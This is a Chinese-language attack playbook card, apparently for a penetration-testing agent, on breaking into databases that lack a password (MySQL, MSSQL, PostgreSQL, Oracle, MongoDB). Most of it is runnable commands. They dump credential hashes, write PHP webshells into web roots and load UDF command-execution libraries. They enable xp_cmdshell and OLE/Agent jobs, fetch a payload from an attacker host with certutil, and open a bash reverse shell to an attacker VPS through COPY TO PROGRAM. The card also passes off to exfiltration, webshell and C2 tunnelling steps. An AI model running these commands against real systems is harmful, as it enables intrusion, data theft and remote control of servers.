---
name: unauth-database
aliases: ["3306空口令能连吗", "数据库root没密码", "库能读能不能写", "从库能不能弹命令", "postgres直接能进"]
description: >-
  数据库端口裸奔、怀疑"没有凭据也能进"时用。触发：3306/1433/5432/1521/27017 开放；
  `mysql -h <TARGET> -u root` 无口令进得去；MSSQL `sa` 空口令；Postgres `trust` 认证；
  Oracle `scott/tiger` 回 `Connected`。产出：库内读到什么 / 能不能写 / 能不能出命令（四档定级），
  以及一条从库到 OS 的可复现路径（或"只有数据面"的结论）。
group: nonweb
chain_stage: ② 未认证达面·数据库
absorbed:
  - mysql-empty-password / mssql-sa-empty / postgres-trust / oracle-default-accounts
  - unauth-exploit（MySQL / MSSQL / PG / Oracle 段）
  - mongodb-unauth（仅"能进 + 能取数"三行判定，语义面归 unauth-middleware）
version: 1.0.0
---

# 未认证数据库（能进 → 取数 → 落执行）

## 一、触发信号

- 端口面：`3306` MySQL/MariaDB、`33060` MySQL X Protocol、`1433` MSSQL（`1434/udp` 是 SQL Browser）、`5432` PostgreSQL（`5433` 常见第二实例）、`1521` Oracle TNS Listener、`27017` MongoDB（`27018/27019` 为分片节点）。
- banner 三态（这是本卡唯一可靠的判据来源）：MySQL `ERROR 1045 (28000): Access denied for user 'root'@'1.2.3.4'` = 活着且有口令、`ERROR 1044 (42000) ... to database` = **已认证只是没库权限**、`Welcome to the MySQL monitor` = 空口令直进；MSSQL `Msg 18456 State 1` = 登录名不存在、`State 8` = 口令错、登录后出 `1>` = 进了；PG `FATAL: password authentication failed` = 有口令、`no pg_hba.conf entry` = 来源被拒、直接出 `=#` = `trust`；Oracle `ORA-01017` = 口令错、`ORA-12514` = SID 错（服务活着）、`Connected to` = 进了。
- 行为级信号：`mysql -h <TARGET> -u root` 不带 `-p` 直接给 SQL 提示符；`psql "host=<TARGET> user=postgres sslmode=disable"` 不要口令；`mongosh "mongodb://<TARGET>:27017"` 直接进 `>`。Redis/Memcached 那类中间件不归本卡。

## 二、判据

| 级别 | 判定 | 门槛 |
|---|---|---|
| `db-read` | 未认证读到**真实业务数据**，且 `count(*)` 与导出条数对得上 | 有内容 + 有量对账；低权只读账号也只到这一档 |
| `db-write` | 写入后**独立读点回读**：`INSERT` 后 `SELECT` 到、`INTO OUTFILE` 后本机 `curl` 到文件、`lo_export` 后 `ls` 到 | 写 + 回读，缺一档不算 |
| `db-exec` | 拿到**命令回显或对端回连**：`xp_cmdshell` 回 `nt authority\system`、`COPY ... FROM PROGRAM` 回 `uid=0`、UDF `sys_eval('id')` 回 `uid=0` | 必须是执行证据；"该配置支持执行"不算 |
| `false-positive` | 能连上但只有低权只读（**记 `db-read`**）、端口是代理/蜜罐、只有 banner 版本号、`@@version` 与实际不符 | 低权只读降为 `db-read`，其余判假阳性 |

硬门槛：**能连不算能取，能取不算能执行。** 判 `db-exec` 必须有一条命令输出或回连记录；写不出回显的（`mysqldump` 全量成功但库是空的、`xp_cmdshell` 回 `NULL` 且文件不存在）退回上一档。

## 三、命令（逐库：探测 → 直连 → 取数 → 落执行）

### 3.0 直连前的三查

```bash
# ① 端口是不是被反代/转发：回 HTML 或不含版本号 = 前面挂了 nginx stream / HAProxy
nmap -Pn -sV -p3306,1433,5432,1521,27017 --script=banner <TARGET>; nc -nv <TARGET> 3306 | head -c 120
# ② 要不要 TLS：用错模式会把"连不上"误判成"没洞"（见 §五 第 5 条）
mysql -h <TARGET> -u root --ssl-mode=DISABLED -e 'select 1'; mysql -h <TARGET> -u root --ssl-mode=REQUIRED -e 'select 1'
psql "host=<TARGET> user=postgres sslmode=disable" -c 'select 1'; psql "host=<TARGET> user=postgres sslmode=require" -c 'select 1'
# ③ 连接数 / 来源限制：确认没把 max_user_connections 或 pg_hba 误判成"没口令"
mysql -h <TARGET> -u root -e "show variables like 'max_connections'; show status like 'Threads_connected';"
psql "host=<TARGET> user=postgres" -c 'show max_connections; select count(*) from pg_stat_activity;'
```

### 3.1 MySQL / MariaDB（3306）

```bash
mysql -h <TARGET> -u root -e 'select version(), current_user(), @@version_compile_os, @@hostname'    # 空口令直连
for u in root mysql admin test guest; do printf '%s: ' $u; mysql -h <TARGET> -u $u -e 'select 1' 2>&1 | head -1; done
# ② 取数：先看账号面（决定能不能写文件），再看库与量
mysql -h <TARGET> -u root -e 'select user,host,plugin,authentication_string from mysql.user'
mysql -h <TARGET> -u root -e 'show databases; select table_schema,table_name,table_rows from information_schema.tables where table_rows>1000 order by 3 desc limit 20;'
mysqldump -h <TARGET> -u root --single-transaction --skip-lock-tables --databases <DB> > db-<DB>.sql && grep -c 'INSERT INTO' db-<DB>.sql
# ③ 落执行三查：谁能写、写哪、能不能被执行
mysql -h <TARGET> -u root -e "select @@secure_file_priv, @@plugin_dir, @@basedir, @@datadir, @@version"
mysql -h <TARGET> -u root -e "select user,host,file_priv,super_priv from mysql.user where user='root'"    # file_priv=Y 才能 INTO OUTFILE
# ③-A INTO DUMPFILE 写马（secure_file_priv 空串=不限路径；有路径=只准写该目录）。必须实测被解析
mysql -h <TARGET> -u root -e "select '<?php @eval(\$_POST[1]);?>' into dumpfile '/var/www/html/x.php'"; curl -s -o /dev/null -w '%{http_code}\n' http://<TARGET>/x.php
# ③-B INTO OUTFILE（单行内容才干净；多行会被 \n 转义截断，二进制用 DUMPFILE）
mysql -h <TARGET> -u root -e "select 0x3c3f706870206576616c28245f504f53545b315d293b3f3e into outfile '/var/www/html/y.php'"
# ③-C UDF：plugin_dir 可写 → 落 .so → 建函数 → 命令执行（lib_mysqludf_sys 的 sys_eval）
mysql -h <TARGET> -u root -e "select unhex('7f454c46...') into dumpfile '/usr/lib/mysql/plugin/udf.so'"
mysql -h <TARGET> -u root -e "create function sys_eval returns string soname 'udf.so'; select sys_eval('id');"
# ③-D 兜底：general_log 写马（不需要 file_priv，需 SUPER + 目录可写）
mysql -h <TARGET> -u root -e "set global general_log_file='/var/www/html/z.php'; set global general_log=on; select '<?php system(\$_GET[1]);?>'; set global general_log=off;"
```

### 3.2 MSSQL（1433）

```bash
python3 mssqlclient.py sa:@<TARGET> -port 1433                # sa 空口令（impacket 写法：sa: 后紧跟 @）
python3 mssqlclient.py sa:'<PASS>'@<TARGET> -port 1433
# ② 取数
SQL> select @@version; select system_user, user, is_srvrolemember('sysadmin');
SQL> select name,state_desc from sys.databases; select name from sys.sql_logins;
# ③ 落执行：xp_cmdshell（sysadmin + 未被策略禁用）
SQL> EXEC sp_configure 'show advanced options',1; RECONFIGURE;
SQL> EXEC sp_configure 'xp_cmdshell',1; RECONFIGURE;
SQL> EXEC xp_cmdshell 'whoami /all'; EXEC xp_cmdshell 'hostname & ipconfig';
# ③-B xp_cmdshell 被策略关死时的替代（COM / Agent 作业 / 读文件 / 出网拉马）
SQL> EXEC sp_configure 'Ole Automation Procedures',1; RECONFIGURE;
SQL> DECLARE @o int; EXEC sp_oacreate 'wscript.shell',@o OUT; EXEC sp_oamethod @o,'run',NULL,'cmd /c whoami > C:\Windows\Temp\w.txt';
SQL> EXEC msdb.dbo.sp_add_job @job_name='j1'; EXEC msdb.dbo.sp_add_jobstep @job_name='j1',@step_name='s1',@subsystem='CMDEXEC',@command='whoami > C:\Windows\Temp\w2.txt'; EXEC msdb.dbo.sp_start_job @job_name='j1';
SQL> SELECT * FROM OPENROWSET(BULK 'C:\Windows\win.ini', SINGLE_CLOB) AS x;      -- 不落命令也能读文件
SQL> EXEC xp_cmdshell 'certutil -urlcache -split -f http://<VPS>/a.exe C:\Windows\Temp\a.exe';   -- 目标能出网时最省事
```

### 3.3 PostgreSQL（5432）

```bash
pg_isready -h <TARGET> -p 5432; psql "host=<TARGET> port=5432 user=postgres dbname=postgres sslmode=disable" -c 'select version()'   # trust 认证无需口令
# ② 取数：先判是不是超级用户（决定下面哪条路能走）
psql "host=<TARGET> user=postgres sslmode=disable" -c '\du' -c 'select rolname,rolsuper,rolcanlogin from pg_roles' -c '\l'
psql "host=<TARGET> user=postgres sslmode=disable" -c 'select usename,passwd from pg_shadow' | head -20
pg_dump "host=<TARGET> user=postgres dbname=<DB>" > db-<DB>.sql && wc -l db-<DB>.sql
# ③ 落执行：COPY ... FROM PROGRAM（9.3+，必须超级用户）——先建表再 FROM PROGRAM 才有回显
psql "host=<TARGET> user=postgres sslmode=disable" -c "create table if not exists t_pwn(x text); copy t_pwn from program 'id'; select * from t_pwn;"
psql "host=<TARGET> user=postgres sslmode=disable" -c "copy (select '') to program 'bash -c \"bash -i >& /dev/tcp/<VPS>/4444 0>&1\"'"
# ③-B 读文件 / 写文件（超级用户或 pg_read_server_files / pg_write_server_files 角色）
psql "..." -c "select pg_read_file('/etc/passwd',0,3000)"; psql "..." -c "select pg_ls_dir('/')"
psql "..." -c "show data_directory; show config_file; show hba_file;"                    # 决定 lo_export 落哪一定可写
psql "..." -c "select lo_from_bytea(0,'<?php system(\$_GET[1]);?>'::bytea)"              # 返回 OID
psql "..." -c "select lo_export(<OID>,'/var/www/html/x.php')"; psql "..." -c "select lo_unlink(<OID>)"
# ③-C 非超级用户的面：dblink 出网 / CREATE EXTENSION 装 plpython3u 或 copy_from
psql "..." -c "select * from dblink('host=<VPS> port=5432 dbname=x user=x','select 1') as t(a int)"
```

### 3.4 Oracle（1521）

```bash
nmap -Pn -p1521 --script oracle-sid-brute,oracle-tns-version <TARGET>; tnsping <TARGET>:1521/<SID>
# ① 默认账号：scott/tiger、system/manager、sys/change_on_install、dbsnmp/dbsnmp
sqlplus -L 'scott/tiger@//<TARGET>:1521/<SID>' <<< 'select * from tab;'
sqlplus -L 'system/manager@//<TARGET>:1521/<SID>' <<< 'select * from session_privs;'
# ② 取数
select username,account_status from dba_users where account_status='OPEN';
select owner,table_name,num_rows from dba_tables where num_rows>10000 order by 3 desc fetch first 20 rows only;
select * from v$parameter where name in ('db_name','audit_trail','remote_os_authent');
# ③ 落执行 A：UTL_FILE 写文件（有 CREATE ANY DIRECTORY 或目录对象）
declare f utl_file.file_type; begin f:=utl_file.fopen('/tmp','x.sh','w'); utl_file.put_line(f,'id > /tmp/p'); utl_file.fclose(f); end;
/
# ③-B 落执行 B：Java 存储过程（有 CREATE PROCEDURE + JAVA 权限；11g 起默认收回，见 §五）
call dbms_java.grant_permission('<USER>','SYS:java.io.FilePermission','<<ALL FILES>>','read,write,execute');
create or replace and compile java source named "Cmd" as
public class Cmd { public static void exec(String c) throws Exception { Runtime.getRuntime().exec(new String[]{"/bin/sh","-c",c}); } }
/
create or replace procedure p_cmd(c varchar2) as language java name 'Cmd.exec(java.lang.String)';
/
exec p_cmd('id > /tmp/p');
# ③-C dbms_xslprocessor / dbms_scheduler 兜底（前者写文件，后者跑 OS 命令需 JOB 权限）
exec dbms_scheduler.create_job(job_name=>'j1',job_type=>'EXECUTABLE',job_action=>'/bin/sh',number_of_arguments=>2,enabled=>false);
exec dbms_scheduler.set_job_argument_value('j1',1,'-c'); exec dbms_scheduler.set_job_argument_value('j1',2,'id > /tmp/p'); exec dbms_scheduler.enable('j1');
```

### 3.5 MongoDB（27017）—— 只留三行判定，语义面不展开

```bash
mongosh "mongodb://<TARGET>:27017/?directConnection=true" --quiet --eval 'db.adminCommand({listDatabases:1}).ok'
mongosh "mongodb://<TARGET>:27017/?directConnection=true" --quiet --eval 'db.adminCommand({getCmdLineOpts:1}).parsed.auth'
mongosh "mongodb://<TARGET>:27017/?directConnection=true" --quiet --eval 'db.adminCommand({getParameter:1,javascriptEnabled:1})'
```

判档：能进 + `listDatabases` 回 `ok:1` → `db-read`；`insertOne` 后 `find` 到 → `db-write`；Mongo 自身不产 OS 执行，落执行走它上面的应用或 `mongod` 配置下沉，**本卡不记 `db-exec`**。文档库语义级（session/token/业务集合 → 打应用）归 `unauth-middleware` §3.2。

### 3.6 落库

```bash
printf '| 库 | 版本 | 端口 | 档位 | 凭据来源 | 拿到什么 | 命中断言 |\n|---|---|---|---|---|---|---|\n' >> runs/<RUN>/02-unauth-database.md
printf '| MySQL | 5.7.34 | 3306 | db-exec | 空口令 root@%% | uid=0 via sys_eval | select sys_eval(%s) |\n' "'id'" >> runs/<RUN>/02-unauth-database.md
```

## 四、升级路径

| 拿到什么 | 下一步 | 交给谁 |
|---|---|---|
| 空口令/默认口令库账号，要往 OS 抬 | 向量选择 + 还原语句 | `db-privesc` |
| 库内业务数据（万条级） | 导出、去重、与服务端声称数对账 | `exfil`、`data-quality-verify` |
| 用户表哈希 / `sys.sql_logins` hash | 离线破解或直接复用 | `credential-attack` |
| 落地马被解析 | 上冰蝎/哥斯拉马 + 建隧道 | `webshell-toolkit`、`tunnel-c2` |
| 链服务器 / `dblink` / `DATABASE LINK` | 横向到下一台库 | `lateral-movement` |
| 库在内网（走隧道打到的） | 铺面、记网段 | `internal-pivot-scan` |
| 库口令来自配置中心 | 配置面取证 | `registry-config-center` |
| 只有 `db-read` 且无写权限 | 转数据价值评估 | `priority-triage` |

## 五、常见假阴性

1. **`root@localhost` 才允许空口令，就判"远程能进"**：`mysql -h <TARGET>` 走的是 `root@<yourIP>` 或 `root@%`，空口令只授给 `localhost` 时远程必回 `1045`。判据是 `select user,host from mysql.user` 的 host 列，不是"root 有空口令"这个传闻；能上跳板机时本地 `mysql -u root` 再验一次。
2. **`secure_file_priv` 指向 `NULL` 就当空**：回 `NULL` = **禁止**导入导出（`INTO OUTFILE` 必失败）；回 `/var/lib/mysql-files/` = 只准写该目录（通常 web 读不到）；只有回**空串**才不限路径。写马前先 `select @@secure_file_priv`，三种值三条不同结论。
3. **`xp_cmdshell` 被策略禁用就收工**：`Msg 15281 ... xp_cmdshell has been disabled` 之后还有 `sp_oacreate`+`sp_oamethod`（需开 `Ole Automation Procedures`）、`msdb` 的 `CMDEXEC` 作业、`OPENROWSET(BULK)` 读文件、`xp_regwrite` 改注册表。另外 `xp_cmdshell` 返回 `NULL` 不是失败，输出被吞了——重定向到文件再 `OPENROWSET` 读回。
4. **pg 的 `COPY ... FROM PROGRAM` 报 `must be superuser` 就判无执行面**：那是权限档不够，不是没面。转 `pg_read_file`（`pg_read_server_files` 即可）、`lo_import/lo_export`（大对象 + `pg_write_server_files`）、`dblink`（外连出网）、`CREATE EXTENSION` 装 `plpython3u`、或 `ALTER ROLE ... SUPERUSER`（能改别人的话）。
5. **`sslmode` / `--ssl-mode` 用错判成连不上**：MySQL 8 在 `require_secure_transport=ON` 时明文连接回 `3159 Connections using insecure transport are prohibited`；PG 服务端强制 SSL 时 `sslmode=disable` 直接断；Mongo 3.6+ 默认 `tlsMode=prefer`，显式 `--tls` 缺 CA 会握手失败。先分别试 `REQUIRED` 与 `DISABLED` 两次再下"连不上"的结论。
6. **Oracle 11g 起 Java 存储过程默认没权限 / 端口是代理或蜜罐**：`ORA-01031`、`ORA-29532` 不是"这条路不存在"，没 DBA 就转 `UTL_FILE`、`dbms_scheduler` 的 `EXECUTABLE` 作业、`dbms_xslprocessor` 写文件；另外 `nc` 拿到 banner 但 `select 1` 报错格式不对、`@@version` 与 banner 矛盾、`mysqldump` 立刻 EOF，就用 `select now()`（值随时间变）与 `select @@hostname`（对得上目标主机名）交叉验证，别把诱捕当战果。

## 六、清理与留痕

- 写马：`INTO OUTFILE` **不覆盖**已存在文件（报 `File exists`），落地前确认路径原本不存在；收工 `rm` 该文件并用 `select load_file('/path/x.php')` 回 `NULL` 确认已删。
- UDF：`drop function sys_eval;` + 删 `@@plugin_dir` 下的 `.so` + `delete from mysql.func where name='sys_eval';`；`general_log` 那条要把 `general_log_file` 与 `general_log` 两处都还原到开工前 `show variables` 的原值。
- MSSQL：开工前抄 `select name,value_in_use from sys.configurations where name in ('xp_cmdshell','Ole Automation Procedures','show advanced options')`，收工逐项 `sp_configure` 回原值再 `RECONFIGURE`；自建作业 `EXEC msdb.dbo.sp_delete_job @job_name='j1'`；`xp_cmdshell` 每条进 SQL Server 错误日志、Windows 4688 记 `cmd.exe` 父进程 `sqlservr.exe`——报告里主动写明这两条痕迹。
- PG / Oracle：`drop table t_pwn;`、`select lo_unlink(<OID>);`、删 `copy program` 写出的文件，先 `show log_statement;` 判留痕（`all` 会存你的 SQL 全文）；`drop procedure p_cmd; drop java source "Cmd";`，用 `show parameter audit_trail` 与 `dba_audit_trail` 判定。
- 所有改动誊进 `runs/<RUN>/02-unauth-database.md`：`库 | 原值 | 我改的 | 回滚语句`。只读操作也要记——"读了哪几张表、多少行"是数据面定级的唯一依据。

## 七、与相邻卡的分工

- 与 `cards/lpe/db-privesc`：**按入口条件分工，不按命令分工。** 本卡管"没有凭据也能进"——空口令、默认口令（`scott/tiger`、`sa` 空、配置里读到的 `root` 口令）、`trust` 认证、未认证 Mongo，产出是四档定级（读到什么 / 能不能写 / 能不能出命令）；手里一旦是**已确认可用的凭据、且动作是"从这个库权限往上抬到 OS"**，走 `db-privesc`，它产出向量 + 命令 + 还原语句。两卡 SQL 刻意重叠（同一套 `INTO OUTFILE` / UDF / `xp_cmdshell` / `COPY PROGRAM`），冲突时按入口条件判归属。
- 与 `registry-config-center`：库口令多半是它从配置中心读出来的，那一半归它；本卡从"我有一条能连的凭据 / 空口令"开始。
- 与 `unauth-middleware`：Redis/Memcached/ES/Docker/MQ 归它；Mongo 的"能进 + 能取数"本卡只留 §3.5 三行判定，语义面与打应用归它。
- 与 `sqli`、`sqlmap`：注入点挖库在那边，本卡从"我有直连能力"开始，不走注入。
- 与 `credential-attack`：库内脱出的 hash / NTLM 上线破解与口令复用归它。
- 与 `lateral-movement`、`exfil`：链服务器（`sys.servers`）、`dblink`、`DATABASE LINK` 往下一台跳归前者；数据面确定后的通道选择与限速校验归后者。
